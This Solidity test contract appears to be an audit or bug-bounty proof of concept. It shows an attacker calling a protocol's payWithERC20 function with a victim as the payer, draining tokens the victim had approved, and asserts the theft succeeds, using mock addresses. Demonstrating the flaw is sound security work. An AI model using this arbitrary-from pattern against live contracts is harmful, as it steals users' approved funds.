// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L00_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _setupVictimApproval() private {
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictimApproval();

        uint256 allowance = mockToken.allowance(VICTIM, address(blueprint));
        assertEq(allowance, 100e18, "victim approval not set");

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), allowance, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not drain victim funds");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim funds not drained");
    }
}
